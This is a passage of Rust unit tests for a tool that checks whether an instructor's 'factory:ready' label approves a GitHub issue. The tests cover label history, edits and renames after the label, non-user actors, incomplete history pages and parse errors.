                judge_approval(issue, READY, &instructors, &[]),
                judge_chosen_label(issue, label, &instructors, &[]),
                "{issue:?}"
            );
            assert_eq!(
                judge_claimed_approval(issue, READY, &project_identity(None), &instructors),
                judge_chosen_label(issue, label, &instructors, &[]),
                "{issue:?}"
            );
        }
    }

    // ---- claimed_approval ----

    #[test]
    fn claimed_approval_reads_the_history_once_and_judges_it_as_of_the_claim() {
        let answer = events_reply(
            &[
                ready_on(LABELED, "tom"),
                ready_off(AFTER, "Softfac-Bot"),
                label_event("LabeledEvent", AFTER, "Softfac-Bot", "factory:triage"),
            ],
            None,
            &creation_only("eve"),
        );
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake
            .claimed_approval(REPO, 6, &project_identity(None), &names(&["tom"]))
            .unwrap();
        assert_eq!(found, approved(LABELED, "tom"));
        assert_eq!(fake.calls(), vec![approval_call()]);
    }

    #[test]
    fn claimed_approval_with_a_malformed_timestamp_is_a_parse_error() {
        for at in ["2026-10-04 10:00:00Z", "", "yesterday"] {
            for answer in [
                events_reply(
                    &[ready_on(LABELED, "tom"), ready_off(at, PROJECT)],
                    None,
                    &creation_only("tom"),
                ),
                events_reply(
                    &[ready_on(LABELED, "tom")],
                    Some(e(at, "tom")),
                    &[e(CREATED, "tom"), e(AFTER, "tom")],
                ),
            ] {
                let fake = FakeTracker::answering([Answer::ok(answer)]);
                let error = fake
                    .claimed_approval(REPO, 6, &project_identity(None), &names(&["tom"]))
                    .unwrap_err();
                assert!(is_parse_error_of(Some(error), &approval_call()), "{at:?}");
                assert_eq!(fake.calls(), vec![approval_call()]);
            }
        }
    }

    // ---- approval ----

    #[test]
    fn approval_reads_the_real_shapes_and_sends_one_call() {
        let real = r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":3,"nodes":[{"__typename":"UnlabeledEvent","createdAt":"2026-10-04T11:36:21Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:building"}},{"__typename":"LabeledEvent","createdAt":"2026-10-04T11:36:21Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:ready"}},{"__typename":"RenamedTitleEvent","createdAt":"2026-10-04T11:48:55Z","actor":{"__typename":"User","login":"rawphp"}}]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"outside-user"}}]}}}}}"#;
        assert_eq!(
            approval_of(real, &["rawphp"]),
            approved("2026-10-04T11:36:21Z", "rawphp")
        );
    }

    #[test]
    fn an_outside_authors_unedited_report_labelled_by_an_instructor_is_approved() {
        // The creation entry is by the author, before the label, and is ignored.
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            None,
            &creation_only("outsider"),
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn an_issue_with_no_history_at_all_is_approved_when_an_instructor_labelled_it() {
        let answer = events_reply(&[ready_on(LABELED, "tom")], None, &[]);
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn the_instructor_comparison_ignores_case() {
        let answer = events_reply(
            &[ready_on(LABELED, "TomK")],
            Some(e(AFTER, "TOMK")),
            &[e(CREATED, "outsider"), e(AFTER, "TOMK")],
        );
        assert_eq!(approval_of(&answer, &["tomk"]), approved(LABELED, "TomK"));
    }

    #[test]
    fn other_labels_in_the_events_are_ignored() {
        let answer = events_reply(
            &[
                label_event("LabeledEvent", "2026-10-04T09:00:00Z", "eve", "bug"),
                ready_on(LABELED, "tom"),
                label_event("UnlabeledEvent", AFTER, "eve", "bug"),
                label_event("LabeledEvent", AFTER, "eve", "factory:readyish"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn a_label_applied_removed_and_applied_again_by_an_instructor_counts_the_later_event() {
        // A non-instructor applied it first and an instructor reviewed and re-applied it.
        let answer = events_reply(
            &[
                ready_on("2026-10-04T09:00:00Z", "eve"),
                ready_off("2026-10-04T09:30:00Z", "tom"),
                ready_on(LABELED, "tom"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn a_label_applied_by_an_instructor_then_reapplied_by_a_non_instructor_is_refused() {
        let answer = events_reply(
            &[
                ready_on("2026-10-04T09:00:00Z", "tom"),
                ready_off("2026-10-04T09:30:00Z", "tom"),
                ready_on(LABELED, "eve"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(Some("eve"), LABELED))
        );
    }

    #[test]
    fn a_label_applied_by_a_non_instructor_is_refused() {
        let answer = events_reply(&[ready_on(LABELED, "eve")], None, &creation_only("eve"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(Some("eve"), LABELED))
        );
    }

    #[test]
    fn a_label_applied_by_a_deleted_account_is_refused() {
        let answer = events_reply(&[ready_on(LABELED, NOBODY)], None, &creation_only("tom"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(None, LABELED))
        );
    }

    #[test]
    fn a_label_that_was_removed_and_not_applied_again_is_not_found() {
        let answer = events_reply(
            &[
                ready_on("2026-10-04T09:00:00Z", "tom"),
                ready_off(LABELED, "tom"),
            ],
            None,
            &creation_only("tom"),
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(Refusal::LabelNotFound)
        );
    }

    #[test]
    fn no_label_events_at_all_is_not_found() {
        let answer = events_reply(&[], None, &creation_only("tom"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(Refusal::LabelNotFound)
        );
    }

    /// `n` events about another label, oldest first.
    fn noise(n: usize) -> Vec<Value> {
        (0..n)
            .map(|i| {
                label_event(
                    if i % 2 == 0 {
                        "LabeledEvent"
                    } else {
                        "UnlabeledEvent"
                    },
                    "2026-10-04T09:00:00Z",
                    "tom",
                    "bug",
                )
            })
            .collect()
    }

    #[test]
    fn a_hundred_events_of_a_longer_history_without_the_label_is_incomplete() {
        let answer = approval_reply(&noise(100), 150, None, &creation_only("tom"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(Refusal::LabelHistoryIncomplete)
        );
    }

    #[test]
    fn a_label_found_among_the_newest_hundred_is_enough_whatever_the_total() {
        let mut events = noise(99);
        events.push(ready_on(LABELED, "tom"));
        let answer = approval_reply(&events, 400, None, &creation_only("tom"));
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn a_removal_among_the_newest_hundred_is_not_a_missing_history() {
        // The label was taken off in view: the history is not why it is missing.
        let mut events = vec![ready_on("2026-10-04T08:30:00Z", "tom")];
        events.extend(noise(98));
        events.push(ready_off(LABELED, "tom"));
        let answer = approval_reply(&events, 100, None, &creation_only("tom"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(Refusal::LabelNotFound)
        );
    }

    #[test]
    fn a_complete_hundred_or_a_short_page_without_the_label_is_only_not_found() {
        // Exactly 100 in all: nothing is hidden.
        let whole = approval_reply(&noise(100), 100, None, &creation_only("tom"));
        assert_eq!(
            approval_of(&whole, &["tom"]),
            refused(Refusal::LabelNotFound)
        );
        // A page short of 100 is not the cut-off that rule is about.
        let short = approval_reply(&noise(99), 120, None, &creation_only("tom"));
        assert_eq!(
            approval_of(&short, &["tom"]),
            refused(Refusal::LabelNotFound)
        );
    }

    #[test]
    fn an_instructor_edit_after_the_label_is_approved() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, "amy")),
            &[e(CREATED, "eve"), e(AFTER, "amy")],
        );
        assert_eq!(
            approval_of(&answer, &["tom", "amy"]),
            approved(LABELED, "tom")
        );
    }

    #[test]
    fn a_non_instructor_edit_after_the_label_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, "eve")),
            &[e(CREATED, "eve"), e(AFTER, "eve")],
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_non_instructor_edit_followed_by_an_instructor_edit_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(LATER, "tom")),
            &[e(CREATED, "eve"), e(AFTER, "eve"), e(LATER, "tom")],
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn an_edit_by_a_deleted_account_after_the_label_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, NOBODY)),
            &[e(CREATED, "eve"), e(AFTER, NOBODY)],
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn edits_before_the_label_are_ignored_whoever_made_them() {
        // The instructor approved the text as it stood when they applied the label.
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e("2026-10-04T09:30:00Z", "eve")),
            &[
                e(CREATED, "eve"),
                e("2026-10-04T09:00:00Z", NOBODY),
                e("2026-10-04T09:30:00Z", "eve"),
            ],
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn an_edit_in_the_same_second_as_the_label_counts_as_after_it() {
        let stranger = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(LABELED, "eve")),
            &[e(CREATED, "eve"), e(LABELED, "eve")],
        );
        assert_eq!(
            approval_of(&stranger, &["tom"]),
            refused(edited_after(LABELED))
        );
        // An instructor's edit in that second is fine, and one second earlier is before it.
        let instructor = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(LABELED, "tom")),
            &[e(CREATED, "eve"), e(LABELED, "tom")],
        );
        assert_eq!(approval_of(&instructor, &["tom"]), approved(LABELED, "tom"));
        let before = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e("2026-10-04T09:59:59Z", "eve")),
            &[e(CREATED, "eve"), e("2026-10-04T09:59:59Z", "eve")],
        );
        assert_eq!(approval_of(&before, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn only_the_label_that_is_in_force_sets_the_cut_off_for_edits() {
        // An edit between an old, removed label and the label now in force is before it.
        let answer = events_reply(
            &[
                ready_on("2026-10-04T09:00:00Z", "tom"),
                ready_off("2026-10-04T09:10:00Z", "tom"),
                ready_on(LABELED, "tom"),
            ],
            Some(e("2026-10-04T09:30:00Z", "eve")),
            &[e(CREATED, "eve"), e("2026-10-04T09:30:00Z", "eve")],
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    /// `n` seconds, one apart, from 10:01:00.
    fn seconds_after_label(n: usize) -> Vec<String> {
        (0..n)
            .map(|i| format!("2026-10-04T10:{}:{}Z", pad(1 + i / 60), pad(i % 60)))
            .collect()
    }

    #[test]
    fn a_full_page_of_edits_is_an_incomplete_history() {
        let times = seconds_after_label(100);
        let history = |n: usize| -> Vec<Edit> { times[..n].iter().map(|t| e(t, "tom")).collect() };
        let last = |n: usize| -> Option<Edit> { Some(e(&times[n - 1], "tom")) };
        let events = || vec![ready_on(LABELED, "tom")];
        assert_eq!(
            approval_of(&events_reply(&events(), last(99), &history(99)), &["tom"]),
            approved(LABELED, "tom")
        );
        assert_eq!(
            approval_of(&events_reply(&events(), last(100), &history(100)), &["tom"]),
            refused(history_cut(LABELED))
        );
    }

    #[test]
    fn an_edit_total_above_the_page_is_an_incomplete_history_when_the_label_may_be_hidden() {
        // Both shown entries are after the label, so older ones could be too.
        let nodes = [e(LATER, "tom"), e(AFTER, "tom")];
        let last = Some(e(LATER, "tom"));
        let run = |total: usize| {
            approval_of(
                &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, &nodes, total),
                &["tom"],
            )
        };
        assert_eq!(run(2), approved(LABELED, "tom"));
        assert_eq!(run(5), refused(history_cut(LABELED)));
    }

    #[test]
    fn the_newest_edit_entry_must_be_the_last_edit() {
        let create = e(CREATED, "tom");
        let last = Some(e(AFTER, "tom"));
        let run = |nodes: &[Edit]| {
            approval_of(
                &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, nodes, nodes.len()),
                &["tom", "amy"],
            )
        };
        assert_eq!(run(&[e(AFTER, "tom"), create]), approved(LABELED, "tom"));
        // Another time, another editor (both instructors), or no entry for it.
        let wrong: [&[Edit]; 4] = [
            &[e("2026-10-04T10:20:00Z", "tom"), create],
            &[e(AFTER, "amy"), create],
            &[create],
            &[],
        ];
        for nodes in wrong {
            assert_eq!(run(nodes), refused(history_cut(LABELED)));
        }
    }

    #[test]
    fn a_visible_stranger_edit_is_named_even_when_the_history_is_also_cut_off() {
        let nodes = [e(AFTER, "eve"), e(CREATED, "tom")];
        let answer = approval_reply_raw(
            &[ready_on(LABELED, "tom")],
            1,
            Some(e(AFTER, "eve")),
            &nodes,
            9,
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn the_label_is_judged_before_the_edits() {
        let answer = events_reply(
            &[ready_on(LABELED, "eve")],
            Some(e(AFTER, "eve")),
            &[e(CREATED, "eve"), e(AFTER, "eve")],
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(Some("eve"), LABELED))
        );
    }

    #[test]
    fn approval_with_no_instructors_approves_nothing() {
        let answer = events_reply(&[ready_on(LABELED, "tom")], None, &creation_only("tom"));
        assert_eq!(
            approval_of(&answer, &[]),
            refused(by_non_instructor(Some("tom"), LABELED))
        );
    }

    /// The error `approval` gives for this answer, or none when it reads it.
    fn approval_error(answer: &str) -> Option<TrackerError> {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        fake.approval(REPO, 6, &names(&["tom"]), &[]).err()
    }

    /// Whether `error` is a parse error that names the call with `call`.
    fn is_parse_error_of(error: Option<TrackerError>, call: &[String]) -> bool {
        match error {
            Some(TrackerError::Other {
                kind: OtherKind::Parse,
                message,
            }) => message.starts_with(&format!(
                "`{}` returned unexpected output",
                command_text(call)
            )),
            _ => false,
        }
    }

    /// Whether `answer` is a parse error that names the approval call.
    fn is_approval_parse_error(answer: &str) -> bool {
        is_parse_error_of(approval_error(answer), &approval_call())
    }

    #[test]
    fn approval_answers_that_cannot_be_read_are_parse_errors() {
        let good = |events: Value, edits: Value| {
            json!({"data": {"repository": {"issue": {
                "timelineItems": {"totalCount": 1, "nodes": events},
                "lastEditedAt": null,
                "editor": null,
                "userContentEdits": edits,
            }}}})
            .to_string()
        };
        let edits = edits_json(&[e(CREATED, "tom")], 1);
        // The control: this one is fine.
        assert!(!is_approval_parse_error(&good(
            json!([ready_on(LABELED, "tom")]),
            edits.clone()
        )));

        for bad in [
            "not json",
            "",
            "{}",
            r#"{"data":{"repository":null}}"#,
            r#"{"errors":[{"message":"x"}]}"#,
            // No label events, no edit history, no total counts.
            r#"{"data":{"repository":{"issue":{"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":0,"nodes":[]}}}}}"#,
            r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":0,"nodes":[]},"lastEditedAt":null,"editor":null}}}}"#,
            r#"{"data":{"repository":{"issue":{"timelineItems":{"nodes":[]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":0,"nodes":[]}}}}}"#,
        ] {
            assert!(is_approval_parse_error(bad), "{bad}");
        }
        // A node missing its time, its label, or its type, or of a type we did not ask for.
        for broken in [
            json!({"__typename": "LabeledEvent", "actor": {"login": "tom"}, "label": {"name": "factory:ready"}}),
            json!({"__typename": "LabeledEvent", "createdAt": LABELED, "actor": {"login": "tom"}}),
            json!({"createdAt": LABELED, "actor": {"login": "tom"}, "label": {"name": "factory:ready"}}),
            json!({"__typename": "ClosedEvent", "createdAt": LABELED}),
        ] {
            assert!(
                is_approval_parse_error(&good(json!([broken.clone()]), edits.clone())),
                "{broken}"
            );
        }
    }

    #[test]
    fn a_malformed_timestamp_is_a_parse_error() {
        for at in [
            "2026-10-04 10:00:00Z",
            "2026-10-04T10:00:00",
            "",
            "yesterday",
        ] {
            // In the label event.
            let in_label = events_reply(&[ready_on(at, "tom")], None, &creation_only("tom"));
            assert!(is_approval_parse_error(&in_label), "label at {at}");
            // In the edit history.
            let in_edit = events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(AFTER, "tom")),
                &[e(CREATED, "tom"), e(at, "tom")],
            );
            assert!(is_approval_parse_error(&in_edit), "edit at {at}");
            // In lastEditedAt.
            let in_last = events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(at, "tom")),
                &[e(CREATED, "tom"), e(at, "tom")],
            );
            assert!(is_approval_parse_error(&in_last), "last edit at {at}");
            let in_rename = events_reply(
                &[ready_on(LABELED, "tom"), rename_event(at, "tom")],
                None,
                &creation_only("tom"),
            );
            assert!(is_approval_parse_error(&in_rename), "rename at {at}");
        }
    }

    #[test]
    fn a_malformed_last_edited_at_alone_is_a_parse_error() {
        for at in ["2026-10-04 10:00:00Z", "", "yesterday"] {
            // Every edit node is well formed; only lastEditedAt is not.
            let answer = events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(at, "tom")),
                &[e(CREATED, "tom"), e(AFTER, "tom")],
            );
            assert!(
                is_approval_parse_error(&answer),
                "approval, last edit at {at:?}"
            );

            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = fake.text_edited_since(REPO, 6, BEFORE).unwrap_err();
            assert!(
                is_parse_error_of(Some(error), &approval_call()),
                "text_edited_since, last edit at {at:?}"
            );
        }
    }

    #[test]
    fn approval_failures_from_gh_are_errors_with_the_call() {
        let failed = FakeTracker::answering([Answer::fail(1, "HTTP 502")]);
        let error = failed.approval(REPO, 6, &names(&["tom"]), &[]).unwrap_err();
        assert_eq!(
            error,
            TrackerError::Other {
                kind: OtherKind::NoAnswer,
                message: format!(
                    "`{}` exited with status 1: HTTP 502",
                    command_text(&approval_call())
                )
            }
        );

        let spawn = FakeTracker::answering([Answer::NotStarted("no such file".into())]);
        let error = spawn.approval(REPO, 6, &names(&["tom"]), &[]).unwrap_err();
        assert_eq!(
            error,
            TrackerError::Other {
                kind: OtherKind::NotStarted,
                message: format!(
                    "cannot start `{}`: no such file",
                    command_text(&approval_call())
                )
            }
        );
    }

    /// `n` instructor renames after the label, oldest first, one second apart.
    fn renames_after_label(n: usize) -> Vec<Value> {
        seconds_after_label(n)
            .iter()
            .map(|at| rename_event(at, "tom"))
            .collect()
    }

    #[test]
    fn a_title_renamed_by_a_non_instructor_after_the_label_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, "eve")],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_title_renamed_by_an_instructor_after_the_label_is_approved() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, "AMY")],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&answer, &["tom", "amy"]),
            approved(LABELED, "tom")
        );
    }

    #[test]
    fn a_rename_by_a_deleted_account_after_the_label_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, NOBODY)],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_stranger_rename_followed_by_an_instructor_rename_is_refused() {
        let answer = events_reply(
            &[
                ready_on(LABELED, "tom"),
                rename_event(AFTER, "eve"),
                rename_event(LATER, "tom"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_stranger_rename_is_refused_even_when_every_body_edit_is_an_instructors() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(LATER, "eve")],
            Some(e(AFTER, "tom")),
            &[e(CREATED, "eve"), e(AFTER, "tom")],
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn renames_before_the_label_in_force_are_ignored() {
        // Before the label, and between a removed label and the one in force.
        let answer = events_reply(
            &[
                rename_event("2026-10-04T08:30:00Z", "eve"),
                ready_on("2026-10-04T09:00:00Z", "tom"),
                ready_off("2026-10-04T09:10:00Z", "tom"),
                rename_event("2026-10-04T09:30:00Z", NOBODY),
                ready_on(LABELED, "tom"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn a_rename_in_the_same_second_as_the_label_counts_as_after_it() {
        let stranger = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(LABELED, "eve")],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&stranger, &["tom"]),
            refused(edited_after(LABELED))
        );
        let instructor = events_reply(
            &[
                rename_event("2026-10-04T09:59:59Z", "eve"),
                ready_on(LABELED, "tom"),
                rename_event(LABELED, "tom"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(approval_of(&instructor, &["tom"]), approved(LABELED, "tom"));
    }

    #[test]
    fn labels_and_renames_share_the_page_and_the_label_in_force_is_enough() {
        // The oldest event shown is before the label, so every event in or after the label's
        // second, the renames included, is on the page: events come oldest first and the page
        // is the newest 100. Nothing before the label matters, whatever the total.
        let mut events = vec![
            rename_event("2026-10-04T09:59:59Z", "eve"),
            ready_on(LABELED, "tom"),
        ];
        events.extend(renames_after_label(98));
        let answer = approval_reply(&events, 400, None, &creation_only("eve"));
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));

        // With the label the oldest event shown, a rename in its second could be on the page
        // before this one.
        let mut oldest = vec![ready_on(LABELED, "tom")];
        oldest.extend(renames_after_label(99));
        let cut = approval_reply(&oldest, 400, None, &creation_only("eve"));
        assert_eq!(
            approval_of(&cut, &["tom"]),
            refused(timeline_short(LABELED))
        );

        // A stranger's rename on that page is seen.
        let mut with_stranger = events.clone();
        with_stranger[50] = rename_event("2026-10-04T10:20:00Z", "eve");
        let seen = approval_reply(&with_stranger, 400, None, &creation_only("eve"));
        assert_eq!(approval_of(&seen, &["tom"]), refused(edited_after(LABELED)));
    }

    #[test]
    fn a_page_of_renames_without_the_label_is_a_missing_label_history_not_a_stranger_edit() {
        // The label is older than all 100 shown events. Nothing shown can be told to be after it.
        let events: Vec<Value> = (0..100).map(|_| rename_event(AFTER, "eve")).collect();
        let answer = approval_reply(&events, 150, None, &creation_only("eve"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(Refusal::LabelHistoryIncomplete)
        );
    }

    /// `n` seconds, one apart, from `hour`:00:00.
    fn edit_times(hour: usize, n: usize) -> Vec<String> {
        (0..n)
            .map(|i| format!("2026-10-04T{}:{}:{}Z", pad(hour), pad(i / 60), pad(i % 60)))
            .collect()
    }

    #[test]
    fn a_hundred_edits_with_the_oldest_shown_before_the_label_are_judged_by_the_visible_ones() {
        // 99 entries before the label (09:xx) and the newest, an instructor's, after it.
        let times = edit_times(9, 99);
        let mut history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
        history.push(e(AFTER, "tom"));
        let events = || vec![ready_on(LABELED, "tom")];
        let answer = events_reply(&events(), Some(e(AFTER, "tom")), &history);
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));

        // The same page with the newest edit by a stranger.
        let mut with_stranger: Vec<Edit> = history[..99].to_vec();
        with_stranger.push(e(AFTER, "eve"));
        let refused_answer = events_reply(&events(), Some(e(AFTER, "eve")), &with_stranger);
        assert_eq!(
            approval_of(&refused_answer, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_hundred_edits_all_after_the_label_cannot_be_judged() {
        let times = seconds_after_label(100);
        let history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(&times[99], "tom")),
            &history,
        );
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(history_cut(LABELED))
        );
    }

    #[test]
    fn a_total_above_the_page_is_judged_when_the_oldest_shown_entry_is_before_the_label() {
        let last = Some(e(LATER, "tom"));
        let run = |nodes: &[Edit]| {
            approval_of(
                &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, last, nodes, 150),
                &["tom"],
            )
        };
        assert_eq!(
            run(&[
                e(LATER, "tom"),
                e(AFTER, "tom"),
                e("2026-10-04T09:30:00Z", "tom")
            ]),
            approved(LABELED, "tom")
        );
        // The oldest shown entry must be strictly before the label.
        assert_eq!(
            run(&[e(LATER, "tom"), e(LABELED, "tom")]),
            refused(history_cut(LABELED))
        );
        assert_eq!(
            run(&[e(LATER, "tom"), e(AFTER, "tom")]),
            refused(history_cut(LABELED))
        );
    }

    #[test]
    fn a_cut_page_still_needs_its_newest_entry_to_be_the_last_edit() {
        let times = edit_times(9, 99);
        let mut nodes: Vec<Edit> = vec![e(LATER, "tom")];
        nodes.extend(times.iter().rev().map(|t| e(t, "tom")));
        assert_eq!(nodes.len(), 100);
        let run = |last: Edit| {
            approval_of(
                &approval_reply_raw(&[ready_on(LABELED, "tom")], 1, Some(last), &nodes, 100),
                &["tom"],
            )
        };
        assert_eq!(run(e(LATER, "tom")), approved(LABELED, "tom"));
        // GitHub says the last edit was another one.
        assert_eq!(run(e(AFTER, "tom")), refused(history_cut(LABELED)));
        assert_eq!(run(e(LATER, "amy")), refused(history_cut(LABELED)));
    }

    #[test]
    fn a_label_applied_by_an_actor_that_is_not_a_user_is_refused_whatever_its_login() {
        for typename in [
            "Bot",
            "Organization",
            "Mannequin",
            "EnterpriseUserAccount",
            "",
        ] {
            let mut event = ready_on(LABELED, "tom");
            event["actor"] = json!({"__typename": typename, "login": "tom"});
            let answer = events_reply(&[event], None, &creation_only("eve"));
            assert_eq!(
                approval_of(&answer, &["tom"]),
                refused(by_non_instructor(Some("tom"), LABELED)),
                "{typename}"
            );
        }
    }

    #[test]
    fn an_actor_without_a_typename_is_not_an_instructor() {
        let mut event = ready_on(LABELED, "tom");
        event["actor"] = json!({"login": "tom"});
        let answer = events_reply(&[event], None, &creation_only("eve"));
        assert_eq!(
            approval_of(&answer, &["tom"]),
            refused(by_non_instructor(Some("tom"), LABELED))
        );
    }

    /// `answer` with the type of the newest history entry's editor replaced.
    fn with_editor_typename(answer: &str, typename: &str) -> String {
        let mut json: Value = serde_json::from_str(answer).unwrap();
        json["data"]["repository"]["issue"]["userContentEdits"]["nodes"][0]["editor"]["__typename"] =
            json!(typename);
        json.to_string()
    }

    #[test]
    fn a_body_edit_or_rename_by_something_that_is_not_a_user_after_the_label_is_refused() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, "tom")),
            &[e(CREATED, "eve"), e(AFTER, "tom")],
        );
        assert_eq!(approval_of(&answer, &["tom"]), approved(LABELED, "tom"));
        for typename in ["Bot", "Mannequin", ""] {
            assert_eq!(
                approval_of(&with_editor_typename(&answer, typename), &["tom"]),
                refused(edited_after(LABELED)),
                "edit by {typename}"
            );
        }

        let mut rename = rename_event(AFTER, "tom");
        rename["actor"] = json!({"__typename": "Bot", "login": "tom"});
        let renamed = events_reply(
            &[ready_on(LABELED, "tom"), rename],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_of(&renamed, &["tom"]),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_creation_entry_by_something_that_is_not_a_user_before_the_label_is_ignored() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            None,
            &creation_only("dependabot"),
        );
        assert_eq!(
            approval_of(&with_editor_typename(&answer, "Bot"), &["tom"]),
            approved(LABELED, "tom")
        );
    }

    // ---- the project's GitHub App bot ----

    /// The bot login of the project's GitHub App, as the minter gives it.
    const APP_BOT: &str = "original-solutions-foundry[bot]";
    /// Its slug: how GraphQL names it, with `__typename: Bot`.
    const APP_SLUG: &str = "original-solutions-foundry";

    #[test]
    fn is_app_bot_matches_each_spelling_github_gives_one_app_and_not_a_user_of_its_slug() {
        // REST.
        assert!(is_app_bot(APP_BOT, None, APP_BOT));
        assert!(is_app_bot("Original-Solutions-Foundry[bot]", None, APP_BOT));
        // `gh pr list`, and the factory's own listings.
        assert!(is_app_bot("app/original-solutions-foundry", None, APP_BOT));
        // GraphQL: the bare slug, told from a person only by `__typename`.
        assert!(is_app_bot(APP_SLUG, Some("Bot"), APP_BOT));
        assert!(is_app_bot(
            "ORIGINAL-SOLUTIONS-FOUNDRY",
            Some("Bot"),
            APP_BOT
        ));
        // A person of the slug's login is not the App.
        assert!(!is_app_bot(APP_SLUG, Some("User"), APP_BOT));
        assert!(!is_app_bot(APP_SLUG, None, APP_BOT));
        // Another App, in any spelling, is not the App.
        assert!(!is_app_bot("other-app[bot]", None, APP_BOT));
        assert!(!is_app_bot("app/other-app", None, APP_BOT));
        assert!(!is_app_bot("other-app", Some("Bot"), APP_BOT));
        assert!(!is_app_bot("original-solutions", Some("Bot"), APP_BOT));
        assert!(!is_app_bot(
            "app/original-solutions-foundry-2",
            None,
            APP_BOT
        ));
        // A name told to be a person's is no App's, whatever it is spelled like.
        assert!(!is_app_bot(APP_BOT, Some("User"), APP_BOT));
        assert!(!is_app_bot(
            "app/original-solutions-foundry",
            Some("User"),
            APP_BOT
        ));
        // A bot with no slug names nobody.
        assert!(!is_app_bot("app/", None, "[bot]"));
        assert!(!is_app_bot("[bot]", None, "[bot]"));
    }

    fn approval_as(answer: &str, who: &[&str], bot: Option<&str>) -> Approval {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake
